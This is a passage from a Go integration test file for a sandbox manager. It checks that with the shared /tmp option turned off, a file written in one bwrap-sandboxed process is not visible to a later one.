		t.Errorf("sentinel not found on host at %s: %v", sharedDir, err)
	}
}

// TestIntegration_SharedTmp_DisabledIsolates verifies that when SharedTmp is
// explicitly disabled the legacy --tmpfs /tmp behaviour is preserved: files
// written in one sandbox invocation are invisible to the next.
func TestIntegration_SharedTmp_DisabledIsolates(t *testing.T) {
	if os.Getenv("SANDBOX_TEST_SKIP_DANGEROUS") == "1" {
		t.Skip("skipping: not running inside outer bwrap")
	}
	off := false
	cfg := &Config{
		Mode:             "enabled",
		PreferredBackend: "bwrap",
		SharedTmp:        &off,
	}
	mgr, err := NewManager(nil, cfg)
	if err != nil {
		t.Fatalf("NewManager: %v", err)
	}
	if mgr.ActiveBackend() != BackendBwrap {
		t.Skipf("bwrap backend not active (got %s)", mgr.ActiveBackend())
	}
	if mgr.SharedTmpDir() != "" {
		t.Errorf("SharedTmpDir should be empty when disabled, got %q", mgr.SharedTmpDir())
	}

	workDir := t.TempDir()
	policy := PolicyStandard(workDir, nil)

	writer := mgr.NewProcess(context.Background(), policy,
		"sh", "-c", "echo isolated > /tmp/ai_isolated_probe")
	if out, err := writer.CombinedOutput(); err != nil {
		t.Fatalf("writer step failed: %v\nout=%s", err, out)
	}

	reader := mgr.NewProcess(context.Background(), policy,
		"sh", "-c", "test -e /tmp/ai_isolated_probe && echo FOUND || echo GONE")
	out, _ := reader.CombinedOutput()
	if got := strings.TrimSpace(string(out)); got != "GONE" {
		t.Errorf("with SharedTmp=false expected file to be GONE across invocations, got %q", got)
	}
}
